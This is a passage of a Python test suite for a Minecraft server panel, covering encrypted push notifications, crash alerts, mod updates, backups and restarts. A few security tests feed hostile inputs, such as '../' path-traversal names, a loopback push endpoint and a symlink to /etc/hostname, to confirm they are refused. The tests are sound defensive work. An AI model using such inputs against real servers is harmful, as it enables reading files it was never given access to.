                                     dependencies=[{"project_id": "dep", "dependency_type": "required"}]),
                             version("L3", "lithium", "3-beta", "2026-03-01", "beta")])
        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Modrinth)
        self.addCleanup(web.server_close)
        self.addCleanup(web.shutdown)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        self.web = f"http://127.0.0.1:{web.server_port}"
        self.more_env = {"PUSH_SERVICES": re.escape(self.web) + r"/push/\w+"}
        super().setUp()
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/updates.py"], text=True, stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, env={**self.more_env, "PATH": "/usr/bin:/bin", "MODRINTH_API": self.web, "MODRINTH_CDN": self.web + "/cdn",
                                                                 "MOJANG_META": self.web, "MOJANG_FILES": self.web, "FABRIC_META": self.web,
                                                                 "PAPER_API": self.web, "PAPER_FILES": self.web + "/paper-files", "NEOFORGE_MAVEN": self.web + "/neoforge", "FORGE_MAVEN": self.web + "/forge",
                                                                 "MOJANG_PROFILES": self.web, "MOJANG_TEXTURES": self.web,
                                                                 "UPDATES_SOCKET": os.path.join(self.dir, "updates.sock")})
        self.addCleanup(helper.communicate)
        self.addCleanup(helper.terminate)
        self.assertEqual(helper.stdout.readline(), "ready\n")

    def settings(self, config):
        super().settings(config)
        config.update(watch_seconds=0.05, patience=0.3, disk_full=2, memory_low=0)
        config["servers"][0].update(updates_socket=os.path.join(self.dir, "updates.sock"), countdown=[0, 0, 0], greet_seconds=0.1, greet_pause=0, start_seconds=3,
                                    poll_seconds=0.1, test_memory=0)
        if not self.with_test_start:
            del config["servers"][0]["test_unit"]

    def phone(self, name):
        """A pretend device: what it gives the panel, and how it reads a message."""
        key, secret = ec.generate_private_key(ec.SECP256R1()), os.urandom(16)
        me = push.point(key)

        def read(body):
            salt, theirs, locked = body[:16], body[21:86], body[86:]
            self.assertEqual(body[16:21], b"\0\0\x10\0A")

            def derive(salt, secret, info, size):  # written out, so it doesn't share mistakes with push.py
                return hmac.new(hmac.new(salt, secret, "sha256").digest(), info + b"\1", "sha256").digest()[:size]
            shared = key.exchange(ec.ECDH(), ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), theirs))
            found = derive(secret, shared, b"WebPush: info\0" + me + theirs, 32)
            text = AESGCM(derive(salt, found, b"Content-Encoding: aes128gcm\0", 16)).decrypt(derive(salt, found, b"Content-Encoding: nonce\0", 12), locked, None)
            self.assertEqual(text[-1:], b"\2")
            return json.loads(text[:-1])
        return {"do": "add", "endpoint": f"{self.web}/push/{name}", "p256dh": push.pack(me), "auth": push.pack(secret), "name": name}, read

    def notify(self, **body):
        return self.ask("/api/notifications", body)

    def test_notifications(self):
        cookie, self.cookie = self.cookie, ""
        self.assertEqual(self.notify(do="list")[0], 401)
        self.cookie = cookie
        status, found = self.notify(do="list")
        self.assertEqual((status, found["devices"]), (200, []))
        phone, read = self.phone("iphone")
        for bad in ({"endpoint": "http://127.0.0.1:1/push/x"}, {"endpoint": self.web + "/push/a/../b"}, {"p256dh": "AAAA"}, {"auth": "AAAA"}, {"auth": None}, {"p256dh": "\u00e9"}):
            self.assertEqual(self.notify(**{**phone, **bad})[0], 400, bad)
        added = self.notify(**phone)[1]
        self.assertEqual([(d["id"], d["name"]) for d in added["devices"]], [(added["you"], "iphone")])
        self.assertEqual(len(self.notify(**phone)[1]["devices"]), 1)  # the same one again
        self.assertNotIn(phone["auth"], json.dumps(self.notify(do="list")[1]))
        self.assertEqual(self.notify(do="test", id=added["you"])[0], 200)
        (path, headers, body), = self.pushed
        self.assertEqual((path, read(body)["title"]), ("/push/iphone", "It works"))
        self.assertNotIn(b"It works", body)
        token, key = re.fullmatch(r"vapid t=(\S+), k=(\S+)", headers["Authorization"]).groups()
        said, _, signed = token.rpartition(".")
        self.assertEqual(key, found["key"])
        signed = push.unpack(signed)
        ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), push.unpack(key)).verify(
            utils.encode_dss_signature(int.from_bytes(signed[:32], "big"), int.from_bytes(signed[32:], "big")), said.encode(), ec.ECDSA(hashes.SHA256()))
        self.assertEqual(json.loads(push.unpack(said.split(".")[1]))["aud"], self.web)
        self.stop()
        self.launch()
        self.assertEqual(self.notify(do="list")[1]["key"], key)  # or every device would have to sign up again
        self.push_says = 500
        self.assertEqual(self.notify(do="test", id=added["you"])[0], 502)
        self.assertEqual(len(self.notify(do="list")[1]["devices"]), 1)
        self.push_says = 410  # switched off on the phone
        self.assertEqual(self.notify(do="test", id=added["you"])[0], 502)
        self.assertEqual(self.notify(do="list")[1]["devices"], [])
        self.notify(**phone)
        self.assertEqual(self.notify(do="remove", id=added["you"])[1]["devices"], [])

    def test_apps_can_ask_whats_wrong(self):
        ask = lambda **more: self.ask("/api/alerts", **more)
        self.assertEqual(ask(headers={"Cookie": ""})[0], 401)
        self.assertEqual(ask(), (200, {"alerts": []}))
        code = self.ask("/api/helpers", {"do": "add", "name": "riley", "role": "viewer"})[1]["code"]
        self.ask("/api/join", {"code": code, "password": "a long password"}, {"Cookie": ""})
        riley = {"Cookie": self.headers.get_all("Set-Cookie")[0].split(";")[0]}
        self.put("lastbackup", "ERROR: the disk is full")
        self.put("active", "failed")
        self.wait_for(lambda: len(ask()[1]["alerts"]) == 2)
        found = {a["id"]: a for a in ask()[1]["alerts"]}
        down = found["down-minecraft"]
        self.assertEqual((down["open"], down["server"], found["backup-minecraft"]["open"]), ("console", "minecraft", "backups"))
        self.assertAlmostEqual(down["since"] / 1000, time.time(), delta=20)
        self.assertEqual([a["id"] for a in ask(headers=riley)[1]["alerts"]], ["down-minecraft"])  # the rest is the owner's
        time.sleep(0.3)
        self.assertEqual({a["id"]: a for a in ask()[1]["alerts"]}["down-minecraft"]["since"], down["since"])  # it doesn't start over
        self.assertFalse(os.path.exists(os.path.join(self.dir, "alerts.json")))  # nobody else was told, or counts as told
        phone, _ = self.phone("iphone")
        self.notify(**phone)
        self.wait_for(self.pushed.copy)  # so a phone still hears about it
        self.put("active", "active")
        self.put("lastbackup", "OK: fine")
        self.wait_for(lambda: ask()[1]["alerts"] == [])

    def test_what_is_worth_a_notification(self):
        phone, read = self.phone("iphone")
        self.notify(**phone)
        titles = lambda: [read(body)["title"] for _, _, body in self.pushed]  # noqa: E731
        time.sleep(0.5)
        self.assertEqual(titles(), [])  # all is well
        self.put("active", "inactive")  # stopped on purpose
        time.sleep(0.7)
        self.assertEqual(titles(), [])
        self.put("active", "failed")
        self.wait_for(self.pushed.copy)
        time.sleep(0.5)
        self.assertEqual(titles(), ["oakcraft is down"])  # only once
        self.stop()
        self.launch()
        time.sleep(0.7)
        self.assertEqual(len(self.pushed), 1)  # also after an update of the panel
        self.put("active", "active")
        self.wait_for(lambda: self.alerts() == {})
        self.put("lastbackup", "ERROR: no space left.")
        self.push_says = 500
        self.wait_for(lambda: len(self.pushed) == 2)
        self.assertEqual(read(self.pushed[1][2])["text"], "oakcraft: no space left.")
        self.wait_for(lambda: "backup-minecraft" in self.alerts())  # written down right after the try
        self.assertFalse(self.alerts()["backup-minecraft"]["sent"])  # so it tries again later
        self.put("lastbackup", "OK: fine")
        self.wait_for(lambda: self.alerts() == {})

    def test_one_crash_is_fine_but_a_few_are_not(self):
        phone, read = self.phone("iphone")
        self.notify(**phone)
        time.sleep(0.3)
        self.put("restarts", "1")  # it came back by itself
        time.sleep(0.5)
        self.assertEqual(self.pushed, [])
        self.put("restarts", "3")
        self.wait_for(self.pushed.copy)
        self.assertEqual([read(body)["title"] for _, _, body in self.pushed], ["oakcraft keeps crashing"])

    def test_a_crash_that_looks_like_a_normal_stop(self):
        phone, read = self.phone("iphone")
        self.notify(**phone)
        started = lambda: [c for c in self.calls() if c.endswith("start minecraft.service")]  # noqa: E731
        self.put("run", "a1")
        self.put("crash", "[12:00:00] [Server thread/ERROR]: This crash report has been saved to: x")
        self.put("stopping", "Stopping minecraft.service")  # it crashed while it was being stopped
        self.put("active", "inactive")
        time.sleep(0.5)
        self.assertIsNone(self.ask("/api/state")[1]["servers"][0]["trouble"])
        self.assertEqual((started(), self.ask("/api/state")[1]["status"]), ([], "offline"))
        os.remove(os.path.join(self.dir, "stopping"))
        for n, run in enumerate(("a2", "a3"), 1):
            self.put("run", run)
            self.wait_for(lambda: len(started()) == n)
        state = self.ask("/api/state")[1]
        self.assertEqual((state["status"], state["servers"][0]["trouble"]["status"]), ("crashed", "crashed"))
        self.assertEqual(self.pushed, [])
        self.put("run", "a4")  # the third in a row
        self.wait_for(self.pushed.copy)
        self.assertEqual(read(self.pushed[0][2])["title"], "oakcraft keeps crashing")
        self.assertEqual(len(started()), 2)
        self.stop()
        self.launch()
        self.assertEqual(self.ask("/api/state")[1]["status"], "crashed")
        time.sleep(0.5)
        self.assertEqual(len(started()), 2)  # still only looked at once

    def test_it_says_why_it_crashed(self):
        why = lambda: self.ask("/api/state")[1]["why"]  # noqa: E731
        out = io.BytesIO(self.mod("lithium", "3"))
        with zipfile.ZipFile(out, "a") as z:
            z.writestr("com/example/lithium/Main.class", b"")
        with open(f"{self.base}/server/mods/lithium-1.jar", "wb") as f:
            f.write(out.getvalue())
        os.makedirs(f"{self.base}/server/crash-reports", exist_ok=True)
        with open(f"{self.base}/server/crash-reports/crash-2026-12-28_14.13.55-server.txt", "w") as f:
            f.write(CRASH_REPORT.replace("weathertools", "lithium"))
        self.assertIsNone(why())
        self.assertEqual(self.do("crash", lines=[])[0], 400)  # only the panel itself asks that
        saved = "[14:13:55] [Server thread/ERROR]: This crash report has been saved to: /opt/minecraft/server/./crash-reports/crash-2026-12-28_14.13.55-server.txt"
        self.put("last-run", "[14:13:50] [Server thread/INFO]: Done (3.1s)!\n" + saved)
        self.put("run", "a1")
        self.put("crash", saved)
        self.put("active", "inactive")
        self.wait_for(why)
        self.assertEqual((why()["title"], why()["mod"], why()["changed"]), ("probably because of Lithium", {"file": "lithium-1.jar", "name": "Lithium", "kind": "mods"}, False))
        self.assertIn("NullPointerException", why()["details"][1])
        first = why()["time"]
        os.remove(os.path.join(self.dir, "crash"))
        self.put("active", "active")
        time.sleep(0.5)
        self.assertEqual(why()["time"], first)  # looked into once, and it stays after the server is back
        self.put("last-run", "java.lang.OutOfMemoryError: Java heap space")  # systemd saw this one itself, and started it again
        self.put("failed-run", json.dumps({"INVOCATION_ID": "a2", "MESSAGE": "minecraft.service: Failed with result 'exit-code'."}))
        self.put("restarts", "1")
        self.wait_for(lambda: why()["kind"] == "memory")
        self.assertNotIn("mod", why())
        self.stop()
        self.launch()
        self.assertEqual(why()["kind"], "memory")

    def test_what_crashed_looks_like(self):
        for line, yes in (("[12:00:00] [Server thread/ERROR]: This crash report has been saved to: /x/crash-1.txt", True), ("[12:00:00] [Server thread/ERROR]: We were unable to save this crash report to disk.", True),
                          ("[12:00:00] [main/ERROR]: Failed to start the minecraft server", True), ("[12:00:00] [Server thread/INFO]: <bob> Failed to start the minecraft server", False),
                          ("[12:00:00] [Server thread/INFO]: <bob> This crash report has been saved to: ha", False), ("[12:00:00] [Server thread/INFO]: [Not Secure] <bob> [x] [y]: This crash report has been saved to", False)):
            self.assertEqual(bool(re.search(panel.CRASHED, line)), yes, line)

    def test_no_copies_on_deskpc(self):
        phone, read = self.phone("iphone")
        self.notify(**phone)
        self.put("copy-keys", f"restrict ssh-ed25519 {'A' * 68} deskpc\n")
        copied = lambda ago, text="OK: deskpc has a verified copy of server-2026-02-12-12-00.tar.gz (3 kept)": json.dumps({"__REALTIME_TIMESTAMP": str(int((time.time() - ago * 86400) * 1e6)), "MESSAGE": text})  # noqa: E731
        self.put("copies", copied(2))
        time.sleep(0.4)
        self.assertEqual(self.pushed, [])
        self.put("copies", copied(4) + "\n" + copied(0, "ERROR: deskpc could not make or verify a copy. See log.txt there."))
        self.wait_for(self.pushed.copy)
        message = read(self.pushed[0][2])
        self.assertEqual((message["title"], message["open"]), ("deskpc hasn't copied a backup", "backups-minecraft"))
        self.assertIn("4 days", message["text"])

    def test_having_to_wait_is_not_an_emergency(self):
        phone, read = self.phone("iphone")
        self.notify(**phone)
        self.send("mods", "lithium-2.jar", self.mod("lithium", "2"))
        self.game.online = 0
        self.hook(f"""case "$*" in "--no-ask-password start minecraft-backup.service") touch {self.dir}/joinnow; sleep 0.5;; esac""")
        self.ask("/api/minecraft/apply", {"players": 0})
        self.wait_for(lambda: os.path.exists(f"{self.dir}/joinnow"))
        self.game.online = 1
        self.assertIn("someone joined meanwhile", self.finish()["error"])
        time.sleep(0.3)
        self.assertEqual(self.pushed, [])

    def alerts(self):
        try:
            with open(os.path.join(self.dir, "alerts.json")) as f:
                return json.load(f)
        except OSError:
            return None

    def test_full_disk_and_low_memory(self):
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        self.put("config", json.dumps({**config, "disk_full": 0, "memory_low": 10 ** 9}))
        phone, read = self.phone("iphone")
        self.notify(**phone)
        self.stop()
        self.launch()
        self.wait_for(lambda: len(self.pushed) == 2)
        self.assertEqual({read(body)["title"] for _, _, body in self.pushed}, {"The disk is almost full", "Memory is running low"})
        self.assertEqual({headers["Topic"] for _, headers, _ in self.pushed}, {"disk", "memory"})

    def updates(self, op, **more):
        return self.ask("/api/minecraft/updates", {"op": op, **more})

    def hook(self, text):
        self.put("hook", "#!/bin/bash\n" + text)
        os.chmod(os.path.join(self.dir, "hook"), 0o755)

    def restart_hook(self, backup="true", restart="true"):
        self.hook(f"""case "$*" in
  "--no-ask-password start minecraft-backup.service") {backup};;
  "--no-ask-password restart minecraft.service") {restart}; MC_COMMAND={self.base}/command MC_BASE={self.base} {sys.executable} -I {ROOT}/app/files.py apply >/dev/null;;
esac""")

    def finish(self):
        for _ in range(100):
            job = self.ask("/api/state")[1]["job"]
            if job["step"] in ("done", "failed"):
                return job
            time.sleep(0.1)
        self.fail(job)

    def ran(self, text):
        with open(os.path.join(self.dir, "calls")) as f:
            return text in f.read()

    def test_check_and_update(self):
        old = hashlib.sha512(self.mod("lithium", "1")).hexdigest()
        spark = hashlib.sha512(self.mod("spark", "1")).hexdigest()
        status, reply = self.updates("check")
        self.assertEqual(status, 200, reply)
        found = reply["updates"]["files"]
        self.assertEqual((found[old]["state"], found[old]["version"], found[old]["needs"]), ("update", "2", ["Needed Mod"]))  # not the beta
        self.assertEqual(found[spark]["state"], "unknown")
        self.assertEqual(set(self.asked[0]), {"hashes", "algorithm"})
        self.assertEqual((self.asked[1]["game_versions"], self.asked[1]["loaders"]), (["26.4"], ["fabric"]))  # the newest of each, in one question
        self.assertIn("26.4", self.asked[2])  # and only what has something newer is looked up
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        status, reply = self.updates("get", hash=old)
        self.assertEqual(status, 200, reply)
        self.assertEqual([(c["do"], c["file"]) for c in reply["pending"]], [("remove", "lithium-1.jar"), ("add", "lithium-2.jar")])
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        self.assertEqual(self.updates("get", hash=spark)[0], 404)

    def test_where_the_names_lead_to(self):
        old, spark = (hashlib.sha512(self.mod(ident, "1")).hexdigest() for ident in ("lithium", "spark"))
        status, reply = self.updates("pages")
        self.assertEqual((status, reply["pages"][old], reply["pages"][spark]), (200, "https://modrinth.com/mod/lithium", None), reply)
        asked = len(self.asked)
        self.assertEqual(self.updates("pages")[1], reply)
        self.assertEqual(len(self.asked), asked)  # it's remembered

    def test_a_wrong_download_is_thrown_away(self):
        self.updates("check")
        old = hashlib.sha512(self.mod("lithium", "1")).hexdigest()
        self.served = self.new[:-1] + b"x"
        self.assertEqual(self.updates("get", hash=old)[0], 422)
        self.served = self.new[:-5]
        self.assertEqual(self.updates("get", hash=old)[0], 400)
        self.assertEqual(self.do("extras")[1]["pending"], [])

    def test_skins(self):
        for _ in range(2):
            self.assertEqual(self.ask("/api/minecraft/skin?player=" + "a" * 32), (200, b"\x89PNG\r\n\x1a\nface"))
            self.assertEqual(self.headers["Content-Type"], "image/png")
            self.assertEqual(self.ask("/api/minecraft/skin?player=" + "b" * 32)[0], 404)
            self.assertEqual(self.ask("/api/minecraft/skin?player=" + "c" * 32)[0], 404)  # a picture from elsewhere isn't fetched
        self.assertEqual(self.skins_asked, 3)  # each once a day
        self.assertEqual(self.ask("/api/minecraft/skin?player=../x")[0], 404)

    def test_updates_need_a_sign_in(self):
        self.cookie = ""
        self.assertEqual(self.updates("check")[0], 401)
        self.assertEqual(self.ask("/api/minecraft/apply", {})[0], 401)

    def test_back_up_and_restart(self):
        self.assertEqual(self.ask("/api/minecraft/apply", {"players": 1})[0], 409)  # nothing is waiting
        self.restart_hook(backup="sleep 1")
        self.do("off", kind="mods", file="spark.jar")
        self.assertEqual(self.ask("/api/minecraft/apply", {"players": 1})[0], 200)
        for action in ("stop", "restart", "backup", "apply"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {})[0], 409, action)
        self.assertEqual(self.do("cancel", kind="mods", file="spark.jar")[0], 409)
        self.assertEqual(self.finish()["step"], "done")
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar.disabled"])
        self.assertTrue(any("restarts for an update in" in c for c in self.game.commands))

    def test_no_restart_when_players_are_unknown(self):
        self.restart_hook()
        self.do("off", kind="mods", file="spark.jar")
        self.game.silent = 99
        status, reply = self.ask("/api/minecraft/apply", {"players": 0})
        self.assertEqual((status, "can't tell" in reply["error"]), (409, True))
        self.put("active", "inactive")  # a stopped server has nobody on
        self.assertEqual(self.ask("/api/minecraft/apply", {"players": 0})[0], 200)
        self.finish()

    def test_a_failed_backup_stops_everything(self):
        self.restart_hook(backup="exit 1")
        self.do("off", kind="mods", file="spark.jar")
        self.ask("/api/minecraft/apply", {"players": 1})
        self.assertIn("backup failed", self.finish()["error"])
        self.assertFalse(self.ran("restart minecraft.service"))
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])

    def test_whoever_joins_meanwhile_is_told(self):
        self.game.online = 0
        self.restart_hook(backup="sleep 1.5")
        self.do("off", kind="mods", file="spark.jar")
        self.ask("/api/minecraft/apply", {"players": 0})
        time.sleep(0.6)
        self.game.online = 1
        self.assertIn("someone joined", self.finish()["error"])
        told = [c for c in self.game.commands if c.startswith("tellraw")]
        self.assertTrue(told[0].startswith("tellraw classy117 "), told)
        self.assertIn("on hold", told[-1])

    def test_someone_joining_stops_the_restart(self):
        self.restart_hook()
        self.do("off", kind="mods", file="spark.jar")
        self.ask("/api/minecraft/apply", {"players": 0})  # the fake server has one player on
        self.assertIn("someone joined", self.finish()["error"])
        self.assertFalse(self.ran("restart minecraft.service"))
        self.put("calls", "")
        self.ask("/api/minecraft/apply", {"players": 1})
        self.assertEqual(self.finish()["step"], "done")
        self.assertFalse(self.ran("start minecraft-backup.service"))  # the fresh backup still counts

    def test_a_server_that_does_not_come_back(self):
        """The old mods go back by themselves."""
        self.restart_hook(restart=f"[ -e {self.dir}/tried ] && echo active > {self.dir}/active || echo failed > {self.dir}/active; touch {self.dir}/tried")
        self.do("off", kind="mods", file="spark.jar")
        self.ask("/api/minecraft/apply", {"players": 1})
        self.assertIn("back how it was", self.finish()["error"])
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        self.assertEqual(self.do("extras")[1]["pending"], [])

    def test_the_sha1_of_a_resource_pack(self):
        self.file("server.properties", "motd=hi\n")
        for link, sha1 in ((f"{self.web}/cdn/data/Look/versions/Pack1/Nice%20pack.zip", "c" * 40), ("https://download.mc-packs.net/pack/" + "d" * 40 + ".zip", "d" * 40),
                           ("https://example.com/pack.zip", ""), (f"{self.web}/cdn/data/Look/versions/Gone/pack.zip", ""), ("", "")):
            _, opened = self.do("read", path="server.properties")
            text = "motd=hi\nresource-pack=" + link.replace(":", "\\:") + "\n" + "".join(line + "\n" for line in opened["text"].splitlines() if "sha1" in line)
            self.assertEqual(self.do("write", path="server.properties", text=text, mark=opened["mark"])[0], 200)
            self.assertEqual(panel.settings_in(self.file("server.properties")).get("resource-pack-sha1", ""), sha1, link)


class UpgradeTest(UpdatesTest):
    """Compatibility, test starts, versions and modes, with a made-up Mojang and Fabric and a pretend Java."""
    with_test_start = True

    def setUp(self):
        super().setUp()
        self.game.online = 0
        self.make_backup()
        self.hooks()

    def make_backup(self, ident="2026-01-01-00-00"):
        os.makedirs(f"{self.base}/backups", exist_ok=True)
        open(f"{self.base}/backups/.lock", "w").close()
        subprocess.run(["bash", "-c", f"cd {self.base} && tar -czf backups/server-{ident}.tar.gz server && cd backups && "
                        f"sha256sum server-{ident}.tar.gz > server-{ident}.tar.gz.sha256"], check=True)

    def hooks(self, restart="true"):
        """systemd, as far as the panel can tell: backups, the test start, restarts and restores."""
        env = f"env MC_BASE={self.base} MC_COMMAND={self.base}/command MIN_FREE=0 TEST_TICKS=0 TEST_SECONDS=20 JVMS={self.base}/jvms"
        app = f"{env} {sys.executable} -I {ROOT}/app"
        self.hook(f"""now=$(date +%F-%H-%M)
case "$*" in
  *"start minecraft-backup.service") cd {self.base} && tar -czf backups/server-$now.tar.gz server && cd backups &&
     sha256sum server-$now.tar.gz > server-$now.tar.gz.sha256; echo "server-$now.tar.gz 5" >> {self.dir}/list;;
  *"start minecraft-test.service") {app}/trial.py prepare && {app}/trial.py run;;
  *"stop minecraft.service") echo inactive > {self.dir}/active;;
  "--no-ask-password start minecraft.service") echo active > {self.dir}/active;;
  *"restart minecraft.service") echo active > {self.dir}/active; {app}/files.py apply >> {self.dir}/applied; {restart};;
  *"start minecraft-restore@"*) ident="$*"; ident=${{ident#*@}}; ident=${{ident%.service}}
     mv {self.base}/server {self.base}/aside && tar -xzf {self.base}/backups/server-$ident.tar.gz -C {self.base};;
esac""")

    def prepare(self, **more):
        status, reply = self.updates("prepare", **more)
        self.assertEqual(status, 200, reply)
        for _ in range(100):
            job = self.ask("/api/state")[1]["job"]
            if job["step"] in ("ready", "failed"):
                return job
            time.sleep(0.1)
        self.fail(job)

    def apply_now(self):
        status, reply = self.ask("/api/minecraft/apply", {"players": 0})
        self.assertEqual(status, 200, reply)
        return self.finish()

    def extras(self):
        return self.do("extras")[1]

    def command(self):
        return subprocess.run([sys.executable, "-I", f"{ROOT}/app/start.py", "--print"], env=self.helper_env, capture_output=True, text=True)

    def test_versions(self):
        for version, wanted, answer in (
                ("26.4.1", "~26.4-", True), ("26.4.1", ">=26.4 <26.5-", True), ("26.5", ">=26.4 <26.5-", False), ("26.5-rc.1", "<26.5-", False),
                ("26.4", "~26.4.1", False), ("1.3.0", "^1.2", True), ("2.0", "^1.2", False), ("26.4.1", "26.4.x", True), ("26.4.1", "26.4", False),
                ("0.27.1+mc26.4", ">=0.27.1", True), ("odd", ">=1", None), ("1.0-beta.2", ">1.0-beta.10", False), ("26.4", ">= 26.4", True), ("3", "*", True)):
            self.assertIs(compat.fits(version, [wanted]), answer, (version, wanted))

    def test_a_missing_mod_blocks_the_restart_and_can_be_added(self):
        self.send("mods", "extra.jar", self.mod("extra", "1", depends={"needed": ">=1", "minecraft": "~26.4"}))
        self.assertEqual([(p["kind"], p["id"]) for p in self.extras()["problems"]], [("missing", "needed")])
        status, reply = self.ask("/api/minecraft/apply", {"players": 0})
        self.assertEqual((status, "needs needed" in reply["error"]), (422, True))
        self.assertFalse(self.ran("start minecraft-backup.service"))
        status, reply = self.updates("add", id="needed")
        self.assertEqual((status, reply["problems"]), (200, []), reply)
        self.assertIn("needed-1.jar", [c["file"] for c in reply["pending"]])
        self.assertEqual(self.updates("add", id="needed")[0], 404)

    def test_settings_files_of_mods(self):
        os.makedirs(f"{self.base}/server/config/spark/deep")
        self.file("config/lithium-server.toml", "x = 1\n")
        self.file("config/spark/deep/c.json", "{ // a comment\n}")
        self.file("config/spark/data.db", "x")
        self.file("config/.hidden.json", "{}")
        os.symlink("/etc/hostname", f"{self.base}/server/config/link.txt")
        found = {one["path"]: one["of"] for one in self.extras()["configs"]}
        self.assertEqual(found["config/lithium-server.toml"], "lithium-1.jar")
        self.assertEqual(found["config/spark/deep/c.json"], "spark.jar")
        self.assertNotIn("config/a.json", found)  # no mod here goes by that name
        self.assertFalse([path for path in found if "etc" in path or "link" in path or "hidden" in path or path.endswith(".db")], found)
        for path in found:
            self.assertEqual(self.do("read", path=path)[0], 200, path)  # whatever is listed can be opened
        opened = self.do("read", path="config/spark/deep/c.json")[1]
        self.assertEqual(self.do("write", path="config/spark/deep/c.json", text="{ // another\n}", mark=opened["mark"])[0], 200)  # it had comments already
        opened = self.do("read", path="config/a.json")[1]
        self.assertEqual(self.do("write", path="config/a.json", text="{ // no\n}", mark=opened["mark"])[0], 422)

    def test_the_settings_go_with_their_mod(self):
        """And they come back with it. Only what's surely its own goes, and an update keeps them."""
        for name in ("spark", "spark-extra", "fabric", "packed"):
            os.makedirs(f"{self.base}/server/config/{name}")
            self.file(f"config/{name}/some.json", "{}")
        for name in ("spark/data.db", "spark-common.toml", "spark.json", "spark-unknown-addon.json", "lithium.properties", "fabric_loader_dependencies.json"):
            self.file("config/" + name, "x = 1\n")
        here = lambda: sorted(os.listdir(f"{self.base}/server/config"))
        before = here()
        self.send("mods", "extra.jar", self.mod("spark-extra", "1", depends={}))
        self.apply()
        self.do("remove", kind="mods", file="spark.jar")
        self.assertEqual(here(), before)  # it waits for the restart
        self.apply()
        self.assertEqual(sorted(set(before) - set(here())), ["spark", "spark-common.toml", "spark.json"])
        found = self.extras()
        self.assertFalse([one for one in found["configs"] if one["of"] is None])
        ident = found["trash"][0]["id"]
        # Putting it back and changing your mind keeps them with it.
        self.do("restore", kind="mods", id=ident)
        self.do("cancel", kind="mods", file="spark.jar")
        self.do("restore", kind="mods", id=self.extras()["trash"][0]["id"])
        self.do("empty")
        self.file("config/spark.json", "mine\n")
        self.apply()
        self.assertEqual((here(), self.file("config/spark/data.db"), self.file("config/spark.json")), (before, "x = 1\n", "mine\n"))
        # The other version of a mod gets the settings of the one it replaces.
        self.send("mods", "lithium-2.jar", self.mod("lithium", "2", depends={}))
        self.apply()
        self.assertEqual(here(), before)
        self.do("remove", kind="mods", file="spark.jar")
        self.apply()
        self.assertNotIn("spark", here())
        self.do("undo")
        self.apply()
        self.assertIn("spark", here())
        self.do("remove", kind="mods", file="spark.jar")
        self.apply()
        self.do("empty")
        self.assertEqual(os.listdir(f"{self.base}/panel-files/trash/settings"), [])

    def test_whose_settings_they_are(self):
        owners = {"spark": "s.jar", "sparkextra": "e.jar", "fabric": "f.jar", "clothconfig": "c.jar"}
        sys.path.insert(0, f"{ROOT}/app")
        import files
        sys.path.pop(0)
        for name, loose, sure in (("spark", "s.jar", "s.jar"), ("spark-client", "s.jar", "s.jar"), ("spark-extra", "e.jar", "e.jar"), ("spark_extra-common", "e.jar", "e.jar"),
                                  ("spark-more", "s.jar", None), ("fabric", "f.jar", "f.jar"), ("fabric_loader_dependencies", None, None), ("cloth-config", "c.jar", "c.jar"), ("c2me", None, None)):
            self.assertEqual((files.owner_of(name, owners), files.owner_of(name, owners, sure=True)), (loose, sure), name)

    def test_a_mod_that_does_not_say_what_it_needs(self):
        self.maps_needs = []
        self.maps_served = self.mod("maps", "1", depends={"fabric": "*", "nowhere": "*"})
        real = self.mod
        self.mod = lambda ident, *a, **more: self.maps_served if ident == "maps" else real(ident, *a, **more)
        status, reply = self.updates("take", kind="mods", id="maps")
        self.assertEqual((status, reply["took"]), (200, ["Maps", "Fabric-Api"]), reply)
        self.assertEqual(sorted(c["file"] for c in reply["pending"]), ["fabric-api-1.jar", "maps-1.jar"])
        self.assertEqual([p["id"] for p in reply["problems"]], ["nowhere"])

    def test_what_a_mod_needs_from_elsewhere(self):
        self.maps_needs = [("looks", "required"), ("late", "required")]  # a texture pack, and one that isn't marked for this version
        status, reply = self.updates("take", kind="mods", id="maps")
        self.assertEqual((status, "needs Late, and there's none for minecraft 26.4" in reply["error"]), (502, True), reply)
        self.exact = {"late": "exact"}
        self.assertEqual(self.updates("take", kind="mods", id="maps")[1]["took"], ["Maps", "Late"])

    def test_versions_from_before_mods_and_datapacks(self):
        with open(f"{self.base}/server/.classypanel.json", "w") as f:
            json.dump({"version": "1.12.2", "loader": None, "launcher": None, "mode": "datapacks"}, f)
        self.fabric = False
        for op in ("find", "take"):
            self.assertIn("datapacks came with minecraft 1.13", self.updates(op, kind="datapacks", id="maps", text="")[1]["error"])
        self.assertIn("no minecraft 1.12.2", self.updates("find", kind="mods", text="")[1]["error"])  # this made-up mojang only has new ones
        with open(f"{self.base}/server/.classypanel.json", "w") as f:
            json.dump({"version": "26.3", "loader": None, "launcher": None, "mode": "datapacks"}, f)
        self.assertIn("there's no fabric for minecraft 26.3", self.updates("find", kind="mods", text="")[1]["error"])
        self.fabric = True
        self.assertEqual(self.updates("find", kind="mods", text="")[0], 200)

    def test_how_old_versions_start(self):
        def flags(version, mode="datapacks"):
            return start.old_logging({"version": version, "mode": mode})
        self.assertEqual([len(flags(v)) for v in ("1.7.10", "1.12.2", "1.16.5", "1.17", "1.18", "1.18.1", "1.20.1", "26.4")], [2, 2, 2, 1, 1, 0, 0, 0])
        self.assertEqual(flags("1.16.5", "paper"), [])
        self.assertTrue(os.path.isfile(flags("1.16.5")[1].partition("=")[2]))
        self.assertEqual([start.safe_mode(v) for v in ("1.9.4", "1.15.2", "1.16", "1.21.1", "26.4")], [False, False, True, True, True])
        self.assertEqual([updates.runs_on(v) for v in (None, 0, 8, 16, 17, 21, 25, 29)], [8, 8, 8, 17, 17, 21, 25, 29])
        self.assertIn("1.7.2 and newer", subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "java", "1.6.4"], capture_output=True, text=True).stderr)

    def test_a_mod_for_a_newer_java(self):
        def made(*javas):
            data = io.BytesIO(self.mod("late", "1"))
